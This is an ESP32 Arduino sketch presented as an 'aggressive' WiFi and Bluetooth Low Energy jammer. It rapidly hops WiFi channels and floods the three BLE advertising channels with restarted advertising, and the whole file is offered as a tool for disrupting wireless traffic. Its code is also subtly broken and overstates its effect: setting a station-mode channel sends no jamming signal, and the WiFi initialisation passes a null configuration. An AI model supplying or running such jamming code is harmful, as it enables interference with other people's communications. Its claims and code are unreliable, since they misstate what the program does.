#include <WiFi.h>
#include "esp_wifi.h"
#include "esp_bt.h"
#include "esp_bt_main.h"
#include "esp_gap_ble_api.h"

unsigned int flag = 0;   // Flag variable to keep track of direction for WiFi channel
unsigned int flagv = 0;  // Flag variable to keep track of direction for BLE advertising channel
int ch = 6;    // WiFi channel (1-13)
int ch1 = 6;   // BLE advertising channel (37, 38, 39 mapped to 1,2,3)

void setWiFiChannel(int channel) {
  esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
  Serial.print("WiFi channel set to: ");
  Serial.println(channel);
}

void setBLEAdvertisingChannel(int channel) {
  // BLE advertising channels are fixed: 37, 38, 39
  // We simulate channel hopping by enabling/disabling advertising on these channels
  esp_ble_gap_stop_advertising();
  esp_ble_adv_params_t adv_params = {};
  adv_params.adv_int_min = 0x20;
  adv_params.adv_int_max = 0x40;
  adv_params.adv_type = ADV_TYPE_IND;
  adv_params.own_addr_type = BLE_ADDR_TYPE_PUBLIC;
  adv_params.channel_map = (esp_ble_adv_channel_t)(1 << channel); // channel 0=37, 1=38, 2=39
  adv_params.adv_filter_policy = ADV_FILTER_ALLOW_SCAN_ANY_CON_ANY;
  esp_ble_gap_start_advertising(&adv_params);
  Serial.print("BLE advertising channel set to: ");
  Serial.println(channel + 37);
}

void floodBLEAdvertising() {
  // Flood BLE advertising channels with continuous advertising packets
  for (int i = 0; i < 3; i++) {
    setBLEAdvertisingChannel(i);
    delay(10); // short delay to keep advertising on each channel
  }
}

void rapidChannelHop() {
  // Rapidly hop WiFi and BLE channels with minimal delay
  ch++;
  if (ch > 13) ch = 1;
  setWiFiChannel(ch);

  ch1++;
  if (ch1 > 3) ch1 = 1;
  setBLEAdvertisingChannel(ch1 - 1);

  delay(5); // small delay to allow jamming effect
}

void setup() {
  Serial.begin(115200);
  delay(1000);
  Serial.println("Starting ESP32 jammer with aggressive WiFi and BLE jamming");

  esp_bt_controller_mem_release(ESP_BT_MODE_CLASSIC_BT);

  esp_bt_controller_config_t bt_cfg = BT_CONTROLLER_INIT_CONFIG_DEFAULT();
  if (esp_bt_controller_init(&bt_cfg) != ESP_OK) {
    Serial.println("Bluetooth controller initialize failed");
    return;
  }
  if (esp_bt_controller_enable(ESP_BT_MODE_BLE) != ESP_OK) {
    Serial.println("Bluetooth controller enable failed");
    return;
  }
  if (esp_bluedroid_init() != ESP_OK) {
    Serial.println("Bluedroid stack initialization failed");
    return;
  }
  if (esp_bluedroid_enable() != ESP_OK) {
    Serial.println("Bluedroid stack enable failed");
    return;
  }

  esp_wifi_stop();
  esp_wifi_deinit();
  esp_wifi_init(NULL);
  esp_wifi_set_mode(WIFI_MODE_STA);
  esp_wifi_start();

  // Initialize channels
  ch = 1;
  ch1 = 1;
  flag = 0;
  flagv = 0;

  setWiFiChannel(ch);
  setBLEAdvertisingChannel(ch1 - 1);
}

void loop() {
  // Aggressive jamming: rapid channel hopping + BLE advertising flood
  rapidChannelHop();
  floodBLEAdvertising();
}
